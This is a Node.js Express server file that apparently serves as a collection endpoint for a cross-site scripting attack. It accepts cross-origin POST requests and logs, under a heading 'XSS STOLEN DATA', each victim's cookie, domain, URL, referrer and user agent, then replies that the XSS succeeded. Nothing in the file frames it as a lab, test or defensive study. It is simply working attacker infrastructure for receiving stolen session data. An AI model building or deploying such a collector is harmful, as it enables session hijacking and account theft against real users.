import express from "express";
import cors from "cors";

const app = express();
app.use(express.json());
app.use(cors());

// Middleware to log all request details
let count  =0; 
app.use((req, res, next) => {
    count +=1 ; 
    console.log(count);
    console.log("========== REQUEST DETAILS ==========");
    console.log("Timestamp:", new Date().toISOString());
    console.log("Method:", req.method);
    console.log("URL:", req.url);
    console.log("Original URL:", req.originalUrl);
    console.log("Base URL:", req.baseUrl);
    console.log("Path:", req.path);
    console.log("Protocol:", req.protocol);
    console.log("Hostname:", req.hostname);
    console.log("IP:", req.ip);
    console.log("IPs:", req.ips);
    console.log("Origin:", req.get("origin") || "N/A");
    console.log("Referer:", req.get("referer") || "N/A");
    console.log("User-Agent:", req.get("user-agent") || "N/A");
    console.log("Content-Type:", req.get("content-type") || "N/A");
    console.log("Accept:", req.get("accept") || "N/A");
    console.log("Accept-Language:", req.get("accept-language") || "N/A");
    console.log("Accept-Encoding:", req.get("accept-encoding") || "N/A");
    console.log("Host:", req.get("host") || "N/A");
    console.log("Connection:", req.get("connection") || "N/A");
    console.log("Authorization:", req.get("authorization") ? "[PRESENT]" : "N/A");
    console.log("Cookies:", req.cookies || req.get("cookie") || "N/A");
    console.log("Query Params:", JSON.stringify(req.query, null, 2));
    console.log("Route Params:", JSON.stringify(req.params, null, 2));
    console.log("Body:", JSON.stringify(req.body, null, 2));
    
    // Log stolen data from XSS payload
    if (req.body) {
        console.log("========== XSS STOLEN DATA ==========");
        console.log("Victim Cookie:", req.body.cookie || "N/A");
        console.log("Victim Domain:", req.body.domain || "N/A");
        console.log("Victim URL:", req.body.url || "N/A");
        console.log("Victim Referrer:", req.body.ref || "N/A");
        console.log("Victim User-Agent:", req.body.ua || "N/A");
        console.log("=====================================");
    }
    
    console.log("Headers:", JSON.stringify(req.headers, null, 2));
    console.log("Is Secure (HTTPS):", req.secure);
    console.log("Is XHR:", req.xhr);
    console.log("Fresh:", req.fresh);
    console.log("Stale:", req.stale);
    console.log("======================================\n");
    next();
});

app.post("/", (req, res) => {
    console.log("xss");

    res.json({ message: "xss succefful" })

})
app.listen(3000);
